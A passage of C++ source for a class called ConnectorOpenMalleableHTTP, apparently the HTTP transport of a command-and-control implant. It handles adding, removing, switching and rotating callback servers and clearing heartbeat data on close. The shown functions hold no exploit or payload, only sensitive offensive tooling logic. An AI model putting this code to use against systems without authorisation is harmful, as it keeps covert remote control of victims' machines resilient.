	ULONG offset = 0;
	const CHAR* modeName = "round_robin";
	if (this->rotation_mode == ROTATION_MODE_FALLBACK)
		modeName = "fallback";
	else if (this->rotation_mode == ROTATION_MODE_RANDOM)
		modeName = "random";
	int header = snprintf(buf, sizeof(buf) - 1, "Rotation mode: %s\n", modeName);
	if (header > 0)
		offset = (ULONG)header;

	for (ULONG i = 0; i < this->server_count; i++) {
		CHAR line[512] = { 0 };
		CHAR* addr = this->server_address[i] ? this->server_address[i] : (CHAR*)"(null)";
		const CHAR* active = (i == this->server_index) ? " (active)" : "";
		int n = snprintf(line, sizeof(line) - 1, "  [%lu] %s:%u%s\n", i + 1, addr, this->server_ports[i], active);
		if (n > 0 && offset + n < sizeof(buf)) {
			memcpy(buf + offset, line, n);
			offset += n;
		}
	}
	buf[offset] = 0;

	outPacker->Pack8(TRUE);
	outPacker->PackStringA(buf);
	return TRUE;
}

BOOL ConnectorOpenMalleableHTTP::HostAdd(ULONG index, CHAR* host, WORD port, Packer* outPacker)
{
	if (!outPacker)
		return FALSE;

	if (!host || StrLenA(host) == 0) {
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Invalid host\n");
		return TRUE;
	}

	ULONG newCount = this->server_count + 1;
	if (index == 0xFFFFFFFF)
		index = this->server_count;
	if (index > this->server_count) {
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Index out of range\n");
		return TRUE;
	}

	CHAR** newAddrs = (CHAR**)MemAllocLocal(newCount * sizeof(CHAR*));
	WORD*  newPorts = (WORD*)MemAllocLocal(newCount * sizeof(WORD));
	if (!newAddrs || !newPorts) {
		if (newAddrs)
			MemFreeLocal((LPVOID*)&newAddrs, newCount * sizeof(CHAR*));
		if (newPorts)
			MemFreeLocal((LPVOID*)&newPorts, newCount * sizeof(WORD));
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Failed to allocate memory\n");
		return TRUE;
	}

	for (ULONG i = 0; i < index; i++) {
		newAddrs[i] = this->server_address[i];
		newPorts[i] = this->server_ports[i];
	}

	ULONG hostLen = StrLenA(host);
	CHAR* hostCopy = (CHAR*)MemAllocLocal(hostLen + 1);
	if (!hostCopy) {
		MemFreeLocal((LPVOID*)&newAddrs, newCount * sizeof(CHAR*));
		MemFreeLocal((LPVOID*)&newPorts, newCount * sizeof(WORD));
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Failed to allocate memory\n");
		return TRUE;
	}
	memcpy(hostCopy, host, hostLen);
	hostCopy[hostLen] = 0;

	newAddrs[index] = hostCopy;
	newPorts[index] = port;
	for (ULONG i = index; i < this->server_count; i++) {
		newAddrs[i + 1] = this->server_address[i];
		newPorts[i + 1] = this->server_ports[i];
	}

	CHAR** oldAddrs = this->server_address;
	WORD*  oldPorts = this->server_ports;
	ULONG oldCount = this->server_count;

	this->server_address = newAddrs;
	this->server_ports   = newPorts;
	this->server_count   = newCount;
	if (this->server_count > 1 && index <= this->server_index)
		this->server_index++;

	if (oldAddrs)
		MemFreeLocal((LPVOID*)&oldAddrs, oldCount * sizeof(CHAR*));
	if (oldPorts)
		MemFreeLocal((LPVOID*)&oldPorts, oldCount * sizeof(WORD));

	CHAR msg[512] = { 0 };
	snprintf(msg, sizeof(msg) - 1, "Host added: %s:%u\n", hostCopy, port);
	outPacker->Pack8(TRUE);
	outPacker->PackStringA(msg);
	return TRUE;
}

BOOL ConnectorOpenMalleableHTTP::HostRemove(ULONG index, Packer* outPacker)
{
	if (!outPacker)
		return FALSE;

	if (index >= this->server_count) {
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Index out of range\n");
		return TRUE;
	}

	if (this->server_count <= 1) {
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Cannot remove the last host\n");
		return TRUE;
	}

	CHAR removedHost[512] = { 0 };
	if (this->server_address[index])
		snprintf(removedHost, sizeof(removedHost) - 1, "%s:%u", this->server_address[index], this->server_ports[index]);

	ULONG oldCount = this->server_count;
	ULONG newCount = oldCount - 1;
	CHAR** newAddrs = (CHAR**)MemAllocLocal(newCount * sizeof(CHAR*));
	WORD*  newPorts = (WORD*)MemAllocLocal(newCount * sizeof(WORD));
	if (!newAddrs || !newPorts) {
		if (newAddrs)
			MemFreeLocal((LPVOID*)&newAddrs, newCount * sizeof(CHAR*));
		if (newPorts)
			MemFreeLocal((LPVOID*)&newPorts, newCount * sizeof(WORD));
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Failed to allocate memory\n");
		return TRUE;
	}

	CHAR* removedAddr = this->server_address[index];
	ULONG outIndex = 0;
	for (ULONG i = 0; i < oldCount; i++) {
		if (i == index)
			continue;
		newAddrs[outIndex] = this->server_address[i];
		newPorts[outIndex] = this->server_ports[i];
		outIndex++;
	}

	CHAR** oldAddrs = this->server_address;
	WORD*  oldPorts = this->server_ports;
	ULONG oldIndex = this->server_index;

	this->server_address = newAddrs;
	this->server_ports = newPorts;
	this->server_count = newCount;

	if (index < oldIndex)
		this->server_index = oldIndex - 1;
	else if (index == oldIndex)
		this->server_index = 0;
	else
		this->server_index = oldIndex;
	if (this->server_index >= this->server_count)
		this->server_index = 0;

	if (removedAddr) {
		ULONG removedLen = StrLenA(removedAddr);
		MemFreeLocal((LPVOID*)&removedAddr, removedLen + 1);
	}
	if (oldAddrs)
		MemFreeLocal((LPVOID*)&oldAddrs, oldCount * sizeof(CHAR*));
	if (oldPorts)
		MemFreeLocal((LPVOID*)&oldPorts, oldCount * sizeof(WORD));

	CHAR msg[512] = { 0 };
	snprintf(msg, sizeof(msg) - 1, "Host removed: %s\n", removedHost);
	outPacker->Pack8(TRUE);
	outPacker->PackStringA(msg);
	return TRUE;
}

BOOL ConnectorOpenMalleableHTTP::HostSetMode(ULONG mode, Packer* outPacker)
{
	if (!outPacker)
		return FALSE;

	if (mode != ROTATION_MODE_ROUND_ROBIN && mode != ROTATION_MODE_FALLBACK && mode != ROTATION_MODE_RANDOM) {
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Mode must be 1 (round_robin), 2 (fallback) or 3 (random)\n");
		return TRUE;
	}

	this->rotation_mode = (BYTE)mode;
	const CHAR* modeName = "round_robin";
	if (mode == ROTATION_MODE_FALLBACK)
		modeName = "fallback";
	else if (mode == ROTATION_MODE_RANDOM)
		modeName = "random";

	CHAR msg[128] = { 0 };
	snprintf(msg, sizeof(msg) - 1, "Host rotation mode set to %s\n", modeName);
	outPacker->Pack8(TRUE);
	outPacker->PackStringA(msg);
	return TRUE;
}

BOOL ConnectorOpenMalleableHTTP::HostSwitch(ULONG index, Packer* outPacker)
{
	if (!outPacker)
		return FALSE;

	if (index >= this->server_count) {
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Index out of range\n");
		return TRUE;
	}

	this->server_index = index;
	this->rotation_mode = ROTATION_MODE_FALLBACK;

	CHAR msg[512] = { 0 };
	snprintf(msg, sizeof(msg) - 1, "Switched to host %lu (%s:%u), mode set to fallback\n", index + 1, this->server_address[index], this->server_ports[index]);
	outPacker->Pack8(TRUE);
	outPacker->PackStringA(msg);
	return TRUE;
}

void ConnectorOpenMalleableHTTP::CloseConnector()
{
	if (this->m_profile) {
		malleable_profile_free((malleable_profile_t*)this->m_profile);
		this->m_profile = NULL;
	}

	if (this->beat_data) {
		memset(this->beat_data, 0, this->beat_size);
		MemFreeLocal((LPVOID*)&this->beat_data, this->beat_size);
		this->beat_data = NULL;
		this->beat_size = 0;
	}

	if (this->headers) {
		DWORD l = StrLenA(this->headers);
		memset(this->headers, 0, l);
		MemFreeLocal((LPVOID*)&this->headers, l + 1);
		this->headers = NULL;
	}
}
